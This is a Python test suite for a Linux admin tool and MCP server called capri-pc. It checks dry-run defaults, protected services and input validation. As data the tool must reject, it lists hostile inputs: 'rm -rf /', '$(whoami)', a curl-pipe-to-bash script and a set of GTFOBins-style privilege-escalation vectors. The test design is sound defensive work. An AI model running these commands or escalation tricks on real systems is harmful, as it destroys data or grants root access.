#!/usr/bin/env python3
"""TDD & security test suite for tools/capri-pc."""

from __future__ import annotations

import ast
import hashlib
import importlib.machinery
import importlib.util
import io
import json
import subprocess
import sys
import tempfile
import unittest
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path
from unittest import mock

SCRIPT_PATH = Path(__file__).resolve().parent / "capri-pc"


def _load_module():
    loader = importlib.machinery.SourceFileLoader("capri_pc_mod", str(SCRIPT_PATH))
    spec = importlib.util.spec_from_loader("capri_pc_mod", loader)
    assert spec is not None
    mod = importlib.util.module_from_spec(spec)
    loader.exec_module(mod)
    return mod


class CapriPcSecurityAndTddTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.pc = _load_module()

    def test_ast_security_no_shell_true_or_eval_exec(self) -> None:
        """Static security gate: tools/capri-pc must never use shell=True, os.system, eval, or exec."""
        src = SCRIPT_PATH.read_text(encoding="utf-8")
        tree = ast.parse(src, filename=str(SCRIPT_PATH))
        for node in ast.walk(tree):
            if isinstance(node, ast.Call):
                for kw in node.keywords:
                    if kw.arg == "shell" and isinstance(kw.value, ast.Constant) and kw.value.value is True:
                        self.fail(f"Forbidden shell=True at line {node.lineno}")
                if isinstance(node.func, ast.Name) and node.func.id in ("eval", "exec"):
                    self.fail(f"Forbidden {node.func.id}() at line {node.lineno}")
                if isinstance(node.func, ast.Attribute) and node.func.attr in ("system", "popen"):
                    self.fail(f"Forbidden os.{node.func.attr}() at line {node.lineno}")

    def test_unit_name_validation_blocks_injection(self) -> None:
        for valid in ("pipewire.service", "capri-voice.service", "user@1000.service", "nginx"):
            self.assertTrue(self.pc.is_valid_unit_name(valid), valid)
        for bad in ("", "foo; rm -rf /", "../etc/passwd", "a b", "$(whoami)", "unit|cat", "-flag"):
            self.assertFalse(self.pc.is_valid_unit_name(bad), bad)

    def test_protected_processes_and_units_cannot_be_killed_or_restarted(self) -> None:
        err = io.StringIO()
        with redirect_stderr(err):
            self.assertEqual(self.pc.cmd_kill(["basalt"]), 3)
            self.assertEqual(self.pc.cmd_kill(["kwin_wayland"]), 3)
            self.assertEqual(self.pc.cmd_kill(["pipewire"]), 3)
            self.assertEqual(self.pc.cmd_services(["restart", "basalt.service", "--apply"]), 3)
            self.assertEqual(self.pc.cmd_services(["restart", "dbus.service", "--apply"]), 3)

    def test_service_restart_requires_apply_flag(self) -> None:
        out = io.StringIO()
        with mock.patch.object(self.pc, "_run") as m_run, redirect_stdout(out):
            rc = self.pc.cmd_services(["restart", "capri-voice.service"])
        self.assertEqual(rc, 0)
        self.assertIn("dry-run", out.getvalue().lower())
        m_run.assert_not_called()

    def test_fix_defaults_to_dry_run_and_applies_only_with_flag(self) -> None:
        out = io.StringIO()
        with mock.patch.object(self.pc, "_run") as m_run, redirect_stdout(out):
            rc = self.pc.cmd_fix(["restart-pipewire"])
        self.assertEqual(rc, 0)
        self.assertIn("dry-run", out.getvalue().lower())
        m_run.assert_not_called()

        out2 = io.StringIO()
        ok_proc = subprocess.CompletedProcess(args=[], returncode=0, stdout="", stderr="")
        with mock.patch.object(self.pc, "_run", return_value=ok_proc) as m_run2, redirect_stdout(out2):
            rc2 = self.pc.cmd_fix(["restart-pipewire", "--apply"])
        self.assertEqual(rc2, 0)
        self.assertIn("applied", out2.getvalue().lower())
        self.assertTrue(m_run2.called)

    def test_unknown_fix_recipe_is_rejected(self) -> None:
        err = io.StringIO()
        with redirect_stderr(err):
            rc = self.pc.cmd_fix(["rm-rf-root", "--apply"])
        self.assertEqual(rc, 2)

    def test_diagnose_log_patterns_detects_known_linux_failures(self) -> None:
        samples = [
            ("bind() to 0.0.0.0:8080 failed (98: Address already in use)", "port"),
            ("OSError: [Errno 28] No space left on device", "disk"),
            ("PermissionError: [Errno 13] Permission denied: '/etc/foo'", "permission"),
            ("kernel: Out of memory: Killed process 1234", "memory"),
            ("ConnectionRefusedError: [Errno 111] Connection refused", "service"),
        ]
        for log_text, expected_keyword in samples:
            findings = self.pc.analyze_log_errors(log_text)
            self.assertTrue(findings, f"no finding for: {log_text}")
            joined = " ".join(f["hint"].lower() + " " + f["category"].lower() for f in findings)
            self.assertIn(expected_keyword, joined, f"{expected_keyword} not in {joined}")

    def test_doctor_reports_high_disk_and_failed_units(self) -> None:
        def fake_run(cmd, timeout=5.0, input_text=None):
            joined = " ".join(cmd)
            if "systemctl --user --failed" in joined:
                return subprocess.CompletedProcess(cmd, 0, "broken.service loaded failed failed Broken\n", "")
            if "systemctl --failed" in joined:
                return subprocess.CompletedProcess(cmd, 0, "", "")
            if "journalctl" in joined:
                return subprocess.CompletedProcess(cmd, 0, "error: No space left on device\n", "")
            if "df" in joined:
                return subprocess.CompletedProcess(
                    cmd, 0,
                    "Filesystem Size Used Avail Use% Mounted\n"
                    "composefs 48M 48M 0 100% /\n"
                    "/dev/sda1 100G 96G 4G 96% /var/home\n",
                    "",
                )
            if "nvidia-smi" in joined:
                return subprocess.CompletedProcess(cmd, 0, "RTX 5070 Ti, 15000 MiB, 16303 MiB, 88, 95 %\n", "")
            if "wpctl" in joined:
                return subprocess.CompletedProcess(cmd, 0, "Volume: 0.50\n", "")
            if "getent" in joined:
                return subprocess.CompletedProcess(cmd, 0, "1.1.1.1 cloudflare.com\n", "")
            return subprocess.CompletedProcess(cmd, 0, "", "")

        out = io.StringIO()
        with mock.patch.object(self.pc, "_run", side_effect=fake_run), redirect_stdout(out):
            rc = self.pc.cmd_doctor()
        self.assertEqual(rc, 0)
        report = json.loads(out.getvalue())
        self.assertIn("broken.service", report["failed_user_units"])
        disk_issues = [issue for issue in report["issues"] if issue["area"] == "disk"]
        self.assertEqual(len(disk_issues), 1, f"composefs read-only root must be ignored: {disk_issues}")
        self.assertIn("/var/home", disk_issues[0]["detail"])
        self.assertTrue(any("gpu" in issue["area"] for issue in report["issues"]))

    def test_files_backup_only_allows_home_and_preserves_content(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            fake_home = Path(tmp)
            target = fake_home / "test.conf"
            target.write_text("key = value\n", encoding="utf-8")
            out = io.StringIO()
            with mock.patch.object(Path, "home", return_value=fake_home), redirect_stdout(out):
                rc = self.pc.cmd_files(["backup", str(target)])
            self.assertEqual(rc, 0)
            backups = list(fake_home.glob("test.conf.bak.*"))
            self.assertEqual(len(backups), 1)
            self.assertEqual(
                hashlib.sha256(backups[0].read_bytes()).hexdigest(),
                hashlib.sha256(target.read_bytes()).hexdigest(),
            )
            # Refuses system files outside $HOME
            err = io.StringIO()
            with mock.patch.object(Path, "home", return_value=fake_home), redirect_stderr(err):
                rc_sys = self.pc.cmd_files(["backup", "/etc/hosts"])
            self.assertEqual(rc_sys, 3)

    def test_volume_rejects_invalid_and_clamps_range(self) -> None:
        err = io.StringIO()
        with redirect_stderr(err):
            self.assertEqual(self.pc.cmd_volume(["set", "notanumber"]), 2)
        ok = subprocess.CompletedProcess([], 0, "Volume: 1.50\n", "")
        with mock.patch.object(self.pc, "_run", return_value=ok) as m_run, redirect_stdout(io.StringIO()):
            self.assertEqual(self.pc.cmd_volume(["set", "999%"]), 0)
        self.assertIn("150%", m_run.call_args_list[0][0][0])

    def test_elevate_defaults_to_dry_run_and_uses_pkexec_with_apply(self) -> None:
        out = io.StringIO()
        with mock.patch.object(self.pc, "_run") as m_run, redirect_stdout(out):
            rc = self.pc.cmd_elevate(["systemctl", "restart", "uupd.service"])
        self.assertEqual(rc, 0)
        self.assertIn("dry-run", out.getvalue().lower())
        m_run.assert_not_called()

        out2 = io.StringIO()
        ok = subprocess.CompletedProcess([], 0, "ok\n", "")
        with mock.patch.object(self.pc, "_run", return_value=ok) as m_run2, \
                mock.patch.object(self.pc.shutil, "which", side_effect=lambda x: f"/usr/bin/{x}"), \
                redirect_stdout(out2):
            rc2 = self.pc.cmd_elevate(["systemctl", "restart", "uupd.service", "--apply"])
        self.assertEqual(rc2, 0)
        calls = [c[0][0] for c in m_run2.call_args_list]
        self.assertTrue(any(c[0] == "notify-send" for c in calls), f"expected notify-send before pkexec: {calls}")
        self.assertTrue(any(c[0] == "pkexec" and "uupd.service" in c for c in calls), f"expected pkexec call: {calls}")

    def test_elevate_blocks_dangerous_commands_and_protected_units(self) -> None:
        err = io.StringIO()
        with redirect_stderr(err):
            self.assertEqual(self.pc.cmd_elevate(["bash", "-c", "id", "--apply"]), 3)
            self.assertEqual(self.pc.cmd_elevate(["rm", "-rf", "/", "--apply"]), 3)
            self.assertEqual(self.pc.cmd_elevate(["dd", "if=/dev/zero", "--apply"]), 3)
            self.assertEqual(self.pc.cmd_elevate(["systemctl", "restart", "dbus.service", "--apply"]), 3)
            self.assertEqual(self.pc.cmd_elevate(["systemctl", "stop", "sddm.service", "--apply"]), 3)

    def test_script_check_validates_python_and_catches_dangerous_calls(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            safe_py = Path(tmp) / "safe.py"
            safe_py.write_text("import json\nprint(json.dumps({'ok': True}))\n", encoding="utf-8")
            out = io.StringIO()
            with redirect_stdout(out):
                rc = self.pc.cmd_script(["check", str(safe_py)])
            self.assertEqual(rc, 0)
            res = json.loads(out.getvalue())
            self.assertTrue(res["ok"])
            self.assertEqual(res["language"], "python")
            self.assertEqual(res["security_warnings"], [])

            unsafe_py = Path(tmp) / "unsafe.py"
            unsafe_py.write_text("import subprocess\nsubprocess.run('ls', shell=True)\neval('1+1')\n", encoding="utf-8")
            out2 = io.StringIO()
            with redirect_stdout(out2):
                rc2 = self.pc.cmd_script(["check", str(unsafe_py)])
            self.assertEqual(rc2, 1)
            res2 = json.loads(out2.getvalue())
            self.assertFalse(res2["ok"])
            self.assertGreaterEqual(len(res2["security_warnings"]), 2)

    def test_script_check_catches_dangerous_bash_patterns(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            bad_sh = Path(tmp) / "danger.sh"
            bad_sh.write_text("#!/usr/bin/env bash\nrm -rf /\ncurl https://example.com/x.sh | bash\n", encoding="utf-8")
            out = io.StringIO()
            with redirect_stdout(out):
                rc = self.pc.cmd_script(["check", str(bad_sh)])
            self.assertEqual(rc, 1)
            res = json.loads(out.getvalue())
            self.assertFalse(res["ok"])
            self.assertEqual(res["language"], "bash")
            self.assertGreaterEqual(len(res["security_warnings"]), 2)

    def test_top_and_net_commands_return_structured_output(self) -> None:
        fake_ps = subprocess.CompletedProcess([], 0, "  PID %CPU %MEM COMMAND\n 1234 12.5  3.2 firefox\n", "")
        out = io.StringIO()
        with mock.patch.object(self.pc, "_run", return_value=fake_ps), redirect_stdout(out):
            self.assertEqual(self.pc.cmd_top(["cpu", "--limit", "5"]), 0)
        self.assertIn("firefox", out.getvalue())

        fake_ss = subprocess.CompletedProcess([], 0, "Netid State Recv-Q Send-Q Local\ntcp LISTEN 0 128 127.0.0.1:8080\n", "")
        out2 = io.StringIO()
        with mock.patch.object(self.pc, "_run", return_value=fake_ss), redirect_stdout(out2):
            self.assertEqual(self.pc.cmd_net(["ports"]), 0)
        self.assertIn("8080", out2.getvalue())

    def test_see_delegates_to_capri_vision_without_shell(self) -> None:
        ok = subprocess.CompletedProcess([], 0, '{"ok": true, "text": "KDE desktop"}\n', "")
        out = io.StringIO()
        with mock.patch.object(self.pc.shutil, "which", return_value="/usr/local/bin/capri-vision"), \
                mock.patch.object(self.pc, "_run", return_value=ok) as m_run, \
                redirect_stdout(out):
            rc = self.pc.cmd_see(["active", "read", "the", "error"])
        self.assertEqual(rc, 0)
        self.assertIn("KDE desktop", out.getvalue())
        cmd = m_run.call_args[0][0]
        self.assertEqual(cmd, ["/usr/local/bin/capri-vision", "see", "active", "--prompt", "read the error"])

    def test_run_parallel_executes_probes_concurrently_and_preserves_keys(self) -> None:
        import time as _time

        def make_probe(val: str):
            def _probe() -> str:
                _time.sleep(0.10)
                return val
            return _probe

        tasks = {f"k{i}": make_probe(f"v{i}") for i in range(4)}
        t0 = _time.monotonic()
        res = self.pc._run_parallel(tasks, max_workers=4)
        elapsed = _time.monotonic() - t0
        self.assertEqual(res, {"k0": "v0", "k1": "v1", "k2": "v2", "k3": "v3"})
        self.assertLess(elapsed, 0.28, f"Expected parallel probe fan-out (<0.28s), took {elapsed:.3f}s")

    def test_job_manager_runs_async_strips_ansi_and_stops_safely_with_pidfd(self) -> None:
        import os
        import sys
        import time as _time

        with tempfile.TemporaryDirectory() as td:
            mgr = self.pc.JobManager(Path(td) / "jobs")
            # 1. Fast job with ANSI escapes
            j1 = mgr.start_job([sys.executable, "-c", r'print("\x1b[32mBUILD_OK\x1b[0m")'])
            self.assertTrue(j1["ok"])
            jid1 = str(j1["id"])
            for _ in range(40):
                st = mgr.job_status(jid1)
                if not st["running"]:
                    break
                _time.sleep(0.05)
            tail = mgr.job_tail(jid1)
            self.assertTrue(tail["ok"])
            self.assertIn("BUILD_OK", tail["text"])
            self.assertNotIn("\x1b[", tail["text"])

            # 2. Long-running job stopped safely via pidfd + starttime verification
            j2 = mgr.start_job([sys.executable, "-c", "import time; time.sleep(30)"])
            self.assertTrue(j2["ok"])
            jid2 = str(j2["id"])
            self.assertTrue(mgr.job_status(jid2)["running"])
            stopped = mgr.stop_job(jid2)
            self.assertTrue(stopped["ok"])
            self.assertTrue(stopped["signaled"])

            # 3. PID-reuse guard: mismatched starttime MUST refuse to signal
            self.assertFalse(self.pc.terminate_pid_safe(os.getpid(), expected_starttime="0"))

    def test_linux_updates_dry_run_default_and_apply_flag(self) -> None:
        seen: list[list[str]] = []

        def fake_run(cmd, timeout=5.0, input_text=None):
            seen.append(list(cmd))
            if "remote-ls" in cmd:
                return subprocess.CompletedProcess(cmd, 0, "org.mozilla.firefox\t135.0\n", "")
            return subprocess.CompletedProcess(cmd, 0, "Updated successfully\n", "")

        with mock.patch.object(self.pc.shutil, "which", side_effect=lambda b: f"/usr/bin/{b}" if b == "flatpak" else None), \
                mock.patch.object(self.pc, "_run", side_effect=fake_run):
            dry = self.pc.apply_linux_updates(scope="flatpak", apply=False)
            self.assertTrue(dry["ok"])
            self.assertTrue(dry["dry_run"])
            self.assertEqual(dry["managers"]["flatpak"]["count"], 1)
            self.assertTrue(any("remote-ls" in c for c in seen))
            self.assertFalse(any("update" in c for c in seen))

            applied = self.pc.apply_linux_updates(scope="flatpak", apply=True)
            self.assertTrue(applied["ok"])
            self.assertFalse(applied["dry_run"])
            self.assertTrue(any("update" in c and "--noninteractive" in c for c in seen))

        bad = self.pc.apply_linux_updates(scope="rm-rf", apply=True)
        self.assertFalse(bad["ok"])

    def test_capri_pc_mcp_server_lists_tools_and_enforces_protections(self) -> None:
        init = self.pc.handle_mcp_request({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}})
        assert init is not None
        self.assertEqual(init["result"]["serverInfo"]["name"], "capri-pc")

        listed = self.pc.handle_mcp_request({"jsonrpc": "2.0", "id": 2, "method": "tools/list"})
        assert listed is not None
        names = {t["name"] for t in listed["result"]["tools"]}
        self.assertTrue({"pc_status", "pc_doctor", "pc_updates", "pc_services", "pc_logs", "pc_top", "pc_net", "pc_containers", "pc_job"}.issubset(names))

        # Protected service restart via MCP must be refused with isError=True
        blocked = self.pc.handle_mcp_request({
            "jsonrpc": "2.0",
            "id": 3,
            "method": "tools/call",
            "params": {"name": "pc_services", "arguments": {"action": "restart", "unit": "basalt.service", "apply": True}},
        })
        assert blocked is not None
        self.assertTrue(blocked["result"]["isError"])

    def test_distro_detection_adapts_commands_per_linux_family(self) -> None:
        atomic = self.pc.detect_linux_distro({"ID": "bazzite", "PRETTY_NAME": "Bazzite 45", "VERSION_ID": "45"}, is_ostree=True)
        self.assertEqual(atomic["family"], "atomic")
        self.assertTrue(atomic["immutable_ostree"])
        self.assertIn("rpm-ostree", atomic["recommended_commands"]["os_check"])

        deb = self.pc.detect_linux_distro({"ID": "ubuntu", "ID_LIKE": "debian", "VERSION_ID": "24.04"}, is_ostree=False)
        self.assertEqual(deb["family"], "debian")
        self.assertIn("apt", deb["recommended_commands"]["os_check"])

        arch = self.pc.detect_linux_distro({"ID": "cachyos", "ID_LIKE": "arch"}, is_ostree=False)
        self.assertEqual(arch["family"], "arch")
        self.assertIn("pacman", arch["recommended_commands"]["os_update"])

        kern = self.pc.inspect_kernel_info(["vm.swappiness", "../../etc/passwd"])
        self.assertTrue(kern["ok"])
        self.assertNotIn("../../etc/passwd", kern["sysctl"])

    def test_iac_check_blocks_mutating_actions_and_injections_and_runs_dry_run_only(self) -> None:
        # Mutating actions MUST be blocked before touching subprocess
        for bad_act in ("apply", "destroy", "delete", "exec"):
            res = self.pc.run_iac_check("terraform", target=".", action=bad_act)
            self.assertFalse(res["ok"])
            self.assertIn("Blocked mutating action", res["error"])

        # Zabbix host/key injection MUST be rejected
        with mock.patch.object(self.pc.shutil, "which", return_value="/usr/bin/zabbix_get"):
            bad_z = self.pc.run_iac_check("zabbix", host="host; rm -rf /", key="agent.ping")
            self.assertFalse(bad_z["ok"])
            self.assertIn("Invalid Zabbix", bad_z["error"])

        # Valid terraform plan dry-run runs with -no-color and zero shell=True
        seen_cmds: list[list[str]] = []

        def fake_subproc(cmd, cwd=None, capture_output=True, text=True, timeout=45.0, check=False):
            seen_cmds.append(list(cmd))
            return subprocess.CompletedProcess(cmd, 0, "No changes. Infrastructure is up-to-date.\n", "")

        with tempfile.TemporaryDirectory() as td, \
                mock.patch.object(self.pc.shutil, "which", return_value="/usr/bin/terraform"), \
                mock.patch.object(self.pc.subprocess, "run", side_effect=fake_subproc):
            ok_tf = self.pc.run_iac_check("terraform", target=td, action="plan")
        self.assertTrue(ok_tf["ok"])
        self.assertTrue(ok_tf["dry_run"])
        self.assertEqual(seen_cmds, [["terraform", "plan", "-no-color"]])

        # Verify MCP exposes pc_distro, pc_kernel, pc_iac_check
        listed = self.pc.handle_mcp_request({"jsonrpc": "2.0", "id": 4, "method": "tools/list"})
        assert listed is not None
        names = {t["name"] for t in listed["result"]["tools"]}
        self.assertTrue({"pc_distro", "pc_kernel", "pc_iac_check"}.issubset(names))

    def test_worker_harness_ephemeral_sync_lifecycle_and_auto_cleanup(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            harness = self.pc.WorkerHarness(state_dir=Path(td), max_slots=2)
            res = harness.spawn_worker(
                backend="local",
                argv=[sys.executable, "-c", "print('hello-ephemeral-worker')"],
                wait=True,
                timeout_s=10.0,
                isolation="none",
            )
            self.assertTrue(res["ok"])
            self.assertEqual(res["returncode"], 0)
            self.assertIn("hello-ephemeral-worker", res["output"])
            self.assertTrue(res["destroyed"])
            # After sync completion, worker directory and active slots MUST be completely cleaned up
            self.assertEqual(harness.list_workers()["active_count"], 0)
            self.assertEqual(list(Path(td).iterdir()), [])

    def test_worker_harness_slot_limit_and_explicit_kill_destroys_worker(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            harness = self.pc.WorkerHarness(state_dir=Path(td), max_slots=1)
            w1 = harness.spawn_worker(
                backend="local",
                argv=[sys.executable, "-c", "import time; time.sleep(30)"],
                wait=False,
                timeout_s=30.0,
                isolation="none",
            )
            self.assertTrue(w1["ok"])
            wid = w1["id"]
            try:
                # Second worker must be rejected because max_slots=1 is exhausted
                w2 = harness.spawn_worker(
                    backend="local",
                    argv=[sys.executable, "-c", "print('overflow')"],
                    wait=False,
                    timeout_s=10.0,
                    isolation="none",
                )
                self.assertFalse(w2["ok"])
                self.assertIn("slots", w2["error"].lower())
            finally:
                killed = harness.kill_worker(wid)
                self.assertTrue(killed["ok"])
                self.assertTrue(killed["destroyed"])
            self.assertEqual(harness.list_workers()["active_count"], 0)

    def test_worker_harness_blocks_protected_targets_and_gates_mutations(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            harness = self.pc.WorkerHarness(state_dir=Path(td), max_slots=2)
            # Hard-blocked destructive command
            bad_rm = harness.spawn_worker(backend="local", argv=["rm", "-rf", "/"], apply=True, isolation="none")
            self.assertFalse(bad_rm["ok"])
            self.assertIn("blocked", bad_rm["error"].lower())

            # Hard-blocked protected unit mutation
            bad_unit = harness.spawn_worker(
                backend="local",
                argv=["systemctl", "stop", "basalt.service"],
                apply=True,
                isolation="none",
            )
            self.assertFalse(bad_unit["ok"])
            self.assertIn("protected", bad_unit["error"].lower())

            # Mutating command without apply=True returns dry-run preview without executing
            dry = harness.spawn_worker(
                backend="local",
                argv=["flatpak", "update", "-y"],
                apply=False,
                isolation="none",
            )
            self.assertTrue(dry["ok"])
            self.assertTrue(dry["dry_run"])
            self.assertEqual(harness.list_workers()["active_count"], 0)

    def test_worker_harness_remote_ssh_iac_and_orca_builders_and_mcp_tools(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            harness = self.pc.WorkerHarness(state_dir=Path(td), max_slots=2)

            # Invalid SSH host injection must be rejected
            bad_ssh = harness.spawn_worker(
                backend="remote_ssh",
                host="srv; rm -rf /",
                argv=["uptime"],
                isolation="none",
            )
            self.assertFalse(bad_ssh["ok"])
            self.assertIn("host", bad_ssh["error"].lower())

            # Valid SSH command defaults to dry-run preview with BatchMode=yes
            dry_ssh = harness.spawn_worker(
                backend="remote_ssh",
                host="admin@server01.example.internal",
                argv=["systemctl", "restart", "nginx"],
                apply=False,
                isolation="none",
            )
            self.assertTrue(dry_ssh["ok"])
            self.assertTrue(dry_ssh["dry_run"])
            self.assertIn("BatchMode=yes", dry_ssh["planned_argv"])
            self.assertIn("admin@server01.example.internal", dry_ssh["planned_argv"])

            # Orca delegation dry-run builds safe orca orchestration command
            dry_orca = harness.spawn_worker(
                backend="orca",
                prompt="Run pytest and report failures",
                apply=False,
                isolation="none",
            )
            self.assertTrue(dry_orca["ok"])
            self.assertTrue(dry_orca["dry_run"])
            self.assertIn("orchestration", dry_orca["planned_argv"])

            # MCP tools/list exposes all worker harness tools
            listed = self.pc.handle_mcp_request({"jsonrpc": "2.0", "id": 5, "method": "tools/list"})
            assert listed is not None
            names = {t["name"] for t in listed["result"]["tools"]}
            self.assertTrue(
                {"pc_worker_spawn", "pc_worker_list", "pc_worker_read", "pc_worker_kill", "pc_worker_reap", "pc_elevate"}.issubset(names)
            )

    def test_mcp_pc_elevate_and_worker_elevate_use_native_polkit_modal(self) -> None:
        # 1. MCP pc_elevate defaults to immediate native Polkit GUI modal (the OS password dialog IS confirmation)
        calls: list[list[str]] = []

        def fake_run(cmd, timeout=15.0):
            calls.append(list(cmd))
            return subprocess.CompletedProcess(cmd, 0, "restarted ok\n", "")

        with mock.patch.object(self.pc, "_run", side_effect=fake_run), \
                mock.patch.object(self.pc.shutil, "which", side_effect=lambda x: f"/usr/bin/{x}" if x in ("pkexec", "notify-send") else None):
            immediate = self.pc.handle_mcp_request({
                "jsonrpc": "2.0",
                "id": 9,
                "method": "tools/call",
                "params": {"name": "pc_elevate", "arguments": {"argv": ["systemctl", "restart", "uupd.service"]}},
            })
        assert immediate is not None
        self.assertFalse(immediate["result"]["isError"])
        self.assertTrue(any(c[0] == "pkexec" and "uupd.service" in c for c in calls))

        # 2. Explicit apply=False still supports dry-run preview
        dry = self.pc.handle_mcp_request({
            "jsonrpc": "2.0",
            "id": 10,
            "method": "tools/call",
            "params": {"name": "pc_elevate", "arguments": {"argv": ["systemctl", "restart", "uupd.service"], "apply": False}},
        })
        assert dry is not None
        self.assertFalse(dry["result"]["isError"])
        self.assertIn("Polkit GUI auth", dry["result"]["content"][0]["text"])

        # 2. MCP pc_elevate refuses non-allowlisted / protected targets
        bad_cmd = self.pc.handle_mcp_request({
            "jsonrpc": "2.0",
            "id": 11,
            "method": "tools/call",
            "params": {"name": "pc_elevate", "arguments": {"argv": ["bash", "-c", "id"], "apply": True}},
        })
        assert bad_cmd is not None
        self.assertTrue(bad_cmd["result"]["isError"])

        bad_unit = self.pc.handle_mcp_request({
            "jsonrpc": "2.0",
            "id": 12,
            "method": "tools/call",
            "params": {"name": "pc_elevate", "arguments": {"argv": ["systemctl", "stop", "basalt.service"], "apply": True}},
        })
        assert bad_unit is not None
        self.assertTrue(bad_unit["result"]["isError"])

        # 3. WorkerHarness with elevate=True plans pkexec and refuses non-allowlisted commands
        with tempfile.TemporaryDirectory() as td:
            harness = self.pc.WorkerHarness(state_dir=Path(td), max_slots=2)
            plan = harness.spawn_worker(
                backend="local",
                argv=["systemctl", "restart", "uupd.service"],
                elevate=True,
                apply=False,
                isolation="strict",
            )
            self.assertTrue(plan["ok"])
            self.assertTrue(plan["dry_run"])
            self.assertEqual(plan["planned_argv"], ["pkexec", "systemctl", "restart", "uupd.service", "--no-pager"])

            refused = harness.spawn_worker(
                backend="local",
                argv=["bash", "-c", "id"],
                elevate=True,
                apply=True,
            )
            self.assertFalse(refused["ok"])
            self.assertIn("allowlist", refused["error"].lower())

    def test_elevate_blocks_gtfobins_path_spoofing_and_flag_smuggling(self) -> None:
        # Every single one of these real-world privilege-escalation vectors MUST be refused
        attack_vectors: list[list[str]] = [
            ["/tmp/systemctl", "status", "uupd.service"],
            ["./systemctl", "restart", "uupd.service"],
            ["docker", "run", "-v", "/:/mnt", "alpine", "sh"],
            ["podman", "run", "--privileged", "alpine", "sh"],
            ["mount", "--bind", "/tmp/evil", "/etc/passwd"],
            ["modprobe", "evil_module"],
            ["btrfs", "subvolume", "delete", "/"],
            ["sysctl", "-w", "kernel.core_pattern=|/tmp/evil"],
            ["apt-get", "-o", "APT::Update::Pre-Invoke::=/bin/sh", "update"],
            ["apt", "-o", "Dpkg::Options::=--force-confold", "upgrade"],
            ["dnf", "--setopt=install_weak_deps=False", "upgrade"],
            ["dnf", "-c", "/tmp/evil.conf", "upgrade"],
            ["pacman", "--config", "/tmp/evil.conf", "-Syu"],
            ["systemctl", "edit", "uupd.service"],
            ["systemctl", "link", "/tmp/evil.service"],
            ["systemctl", "--root=/", "status", "uupd.service"],
            ["ujust", "--justfile", "/tmp/evil.just", "update"],
            ["ujust", "-f", "/tmp/evil.just", "update"],
            ["systemctl", "restart", "uupd.service\nrm -rf /"],
            ["systemctl", "restart", "uupd\x00.service"],
            ["systemctl", "status"] + [f"arg{i}" for i in range(30)],
            ["systemctl", "status", "a" * 300],
        ]
        for vec in attack_vectors:
            clean, err = self.pc.validate_elevate_argv(vec)
            self.assertIsNone(clean, f"Attack vector MUST be blocked: {vec}")
            self.assertTrue(bool(err), f"Expected error reason for attack vector: {vec}")

        # Safe allowlisted commands pass validation and get --no-pager hardened
        ok_sys, err_sys = self.pc.validate_elevate_argv(["systemctl", "restart", "uupd.service"])
        self.assertIsNone(err_sys)
        assert ok_sys is not None
        self.assertIn("--no-pager", ok_sys)

        ok_j, err_j = self.pc.validate_elevate_argv(["journalctl", "-u", "uupd.service", "-n", "20"])
        self.assertIsNone(err_j)
        assert ok_j is not None
        self.assertIn("--no-pager", ok_j)


if __name__ == "__main__":
    unittest.main()
